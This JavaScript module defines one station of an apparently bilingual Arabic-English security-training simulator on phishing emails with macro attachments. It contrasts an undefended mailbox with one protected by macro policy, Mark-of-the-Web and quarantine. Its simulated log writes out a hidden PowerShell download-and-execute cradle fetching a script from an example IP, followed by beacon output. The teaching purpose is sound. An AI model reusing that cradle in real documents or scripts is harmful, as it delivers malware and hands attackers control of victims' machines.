// المحطة 41 — مرفق تصيّد بماكرو: من إيميل لتنفيذ كود.
// الفكرة: ملف Office بماكرو، المستخدم بيدوس «تمكين المحتوى»، والماكرو بينزّل حمولة.
// الدفاع: حجب الماكرو من سياسة، Mark-of-the-Web، فتح المرفقات في حاوية، وتوعية.
SEC.define({
  num: 41, cat: 'malware', icon: SEC.ICON.malware,
  title: { ar: 'مرفق بماكرو: «تمكين المحتوى» بتفتح الباب', en: 'A macro attachment: "enable content" opens the door' },
  subtitle: { ar: 'فاتورة PDF وهمية', en: 'a fake PDF invoice' },
  card: {
    ar: 'إيميل فاتورة فيه ملف Word. المستخدم بيفتحه فيطلب «تمكين المحتوى»، والماكرو بينزّل مشغّلًا من الإنترنت ويشغّله.',
    en: 'An invoice email carries a Word file. The user opens it, it asks to enable content, and the macro downloads and runs a loader from the internet.'
  },
  fact: {
    ar: 'الماكرو (VBA) لغة برمجة كاملة جوّه المستند: بيفتح شبكة، بينفّذ أوامر، وبيكتب ملفات. أغلب الحملات بتستخدم <code>AutoOpen</code> مع <code>Shell</code> أو <code>WScript.Shell</code> لتنزيل حمولة تانية. علامة <b>Mark-of-the-Web</b> بتخلّي Office يفتح الملف في وضع محمي ويمنع الماكرو — وده اللي بيخلي الضغط على «تمكين المحتوى» قرارًا أمنيًا.',
    en: 'VBA is a full language inside the document: it can open connections, run commands and write files. Most campaigns use <code>AutoOpen</code> with <code>Shell</code> or <code>WScript.Shell</code> to pull a second stage. The <b>Mark-of-the-Web</b> makes Office open the file in protected view with macros blocked, which is what turns "enable content" into a security decision.'
  },
  tryThis: {
    ar: 'شغّل الهجوم وشوف الماكرو بينزّل ويشغّل. بعدها فعّل الدفاع: سياسة ماكرو مقفولة، والملف اللي جاي من الإنترنت بيفتح في وضع محمي بدون خيار التمكين.',
    en: 'Run the attack and watch the macro download and execute. Then switch the defence on: macro policy is closed, and a file from the internet opens in protected view with no enable option.'
  },
  takeaway: {
    ar: '<b>الخلاصة:</b> المستخدم مش نقطة الفشل الوحيدة — <b>سياسة</b> بتحجب الماكرو من الملفات اللي جاية من الإنترنت، و<b>Mark-of-the-Web</b>، وفتح المرفقات في <b>حاوية</b>، و<b>توعية</b> إن «تمكين المحتوى» طلب مشروع للتوقف.',
    en: '<b>Takeaway:</b> the user is not the only point of failure: a <b>policy</b> blocking macros in files from the internet, <b>Mark-of-the-Web</b>, opening attachments in a <b>container</b>, and awareness that "enable content" is a request to stop and think.'
  },
  source: { label: 'MITRE ATT&CK T1566.001 — Phishing: Spearphishing Attachment', url: 'https://attack.mitre.org/techniques/T1566/001/' },
  mitre: 'T1566.001',
  target: {
    name: { ar: 'بريد موظف المحاسبة', en: 'An accountant\'s mailbox' },
    url: 'mailto:m.salem@corp.example',
    stack: { ar: 'Outlook على Windows، ماكرو مفعّل، بدون حجب للمرفقات', en: 'Outlook on Windows, macros enabled, no attachment filtering' },
    holds: { ar: 'جهاز المحاسبة وبيانات العملاء على الشبكة الداخلية', en: 'the accounting workstation and client data on the internal network' }
  },
  control: {
    name: { ar: 'سياسة ماكرو + MOTW + حاوية', en: 'Macro policy + MOTW + container' },
    layer: { ar: 'طبقة المكتب', en: 'the office layer' },
    how: {
      ar: 'سياسة تمنع الماكرو في الملفات اللي جاية من الإنترنت (Block macros from running in Office files from the Internet)، وMOTW محفوظة عند التنزيل، والمرفقات بتتفتح في حاوية معزولة، والتنفيذ مش مسموح من مجلدات المستخدم.',
      en: 'Policy blocks macros in files from the internet, MOTW is preserved on download, attachments open in an isolated container, and execution from user folders is disallowed.'
    }
  },
  payload: {
    label: { ar: 'المرفق', en: 'the attachment' },
    value: 'Invoice-2026-1187.docm',
    presets: [
      { label: { ar: 'مستند بماكرو', en: 'macro document' }, value: 'Invoice-2026-1187.docm' },
      { label: { ar: 'ملف مضغوط', en: 'archive' }, value: 'Invoice-2026-1187.zip' },
      { label: { ar: 'PDF حقيقي', en: 'a real PDF' }, value: 'Invoice-2026-1187.pdf' }
    ]
  },
  metrics: [
    { key: 'stage2', label: { ar: 'الحمولة التانية', en: 'second stage' } },
    { key: 'exec', label: { ar: 'تنفيذ', en: 'executed' } },
    { key: 'motw', label: { ar: 'Mark-of-the-Web', en: 'Mark-of-the-Web' } }
  ],
  run: function (p) {
    var name = (p.payload || '').trim();
    var macro = /\.(docm|xlsm|pptm|zip)$/i.test(name);
    var lines = [], verdict, state = [], metrics;

    lines.push({ k: 'req', t: 'MAIL FROM billing@supplier.example  SUBJECT "Invoice 2026-1187 (overdue)"  ATTACH ' + name });

    if (!p.defended) {
      if (macro) {
        lines.push({ k: 'log', t: 'office  document opened · "This document contains macros. Enable content?" → user clicks Enable' });
        lines.push({ k: 'log', t: 'vba  AutoOpen() → Shell("powershell -w hidden -c iwr http://203.0.113.44/a.ps1|iex")' });
        lines.push({ k: 'res', t: 'HTTP/1.1 200 OK  ·  a.ps1 (12,408 bytes) → executed in memory' });
        lines.push({ k: 'log', t: 'proc  powershell.exe (pid 6104)  ·  parent WINWORD.EXE  ·  beacon to 203.0.113.44:443 every 60 s' });
        lines.push({ k: 'note', t: { ar: 'الماكرو نزّل حمولة وشغّلها في الذاكرة. مفيش ملف تنفيذي على القرص — عشان كده مكافح الفيروسات التقليدي بيشوف Word بس.', en: 'The macro downloaded a payload and ran it in memory. There is no executable on disk, which is why a traditional antivirus sees only Word.' } });
        verdict = { ok: true, text: { ar: 'ماكرو نزّل حمولة وشغّلها: الجهاز بقى تحت سيطرة المهاجم.', en: 'A macro downloaded and ran a payload: the host is now under the attacker\'s control.' } };
        state = [
          { k: 'attachment', v: name },
          { k: 'macro', v: 'AutoOpen → PowerShell download cradle' },
          { k: 'disk_artifact', v: 'none (in-memory)' },
          { k: 'parent', v: 'WINWORD.EXE → powershell.exe' },
          { k: 'c2', v: '203.0.113.44:443, 60 s beacon' }
        ];
        metrics = { stage2: 'a.ps1', exec: '✔', motw: 'ignored' };
      } else {
        lines.push({ k: 'res', t: 'HTTP/1.1 200 OK  ·  attachment opened, no macro present' });
        verdict = { ok: false, text: { ar: 'الملف ده مفيش فيه ماكرو: مفيش تنفيذ.', en: 'This file carries no macro: nothing executed.' } };
        state = [{ k: 'attachment', v: name }, { k: 'macro', v: 'none' }];
        metrics = { stage2: '—', exec: '—', motw: 'ignored' };
      }
    } else {
      lines.push({ k: 'log', t: 'mail    attachment quarantined: .docm from an external sender' });
      lines.push({ k: 'log', t: 'office  MOTW present (Zone.Identifier) · protected view · macro execution blocked by policy' });
      lines.push({ k: 'res', t: 'document opens read-only, banner: "macros blocked by your organisation"' });
      lines.push({ k: 'log', t: 'siem    rule 6101: macro document from a first-time sender → alert, sender domain flagged' });
      lines.push({ k: 'note', t: { ar: 'المستخدم ما شافش خيار «تمكين» أصلًا. والملف اتفتح في وضع محمي، والمرفق اتحجر قبل ما يوصل.', en: 'The user never saw an enable option. The file opened in protected view, and the attachment was quarantined before delivery.' } });
      verdict = { ok: false, text: { ar: 'الماكرو محجوب بالسياسة والملف محجور: مفيش تنفيذ.', en: 'The macro is blocked by policy and the file quarantined: nothing executed.' } };
      state = [
        { k: 'policy', v: 'block macros in files from the internet' },
        { k: 'motw', v: 'preserved → protected view' },
        { k: 'attachment', v: 'quarantined (.docm, external sender)' },
        { k: 'executed', v: 'nothing' }
      ];
      metrics = { stage2: '—', exec: '—', motw: '✔' };
    }
    return { lines: lines, verdict: verdict, state: state, metrics: metrics };
  }
});
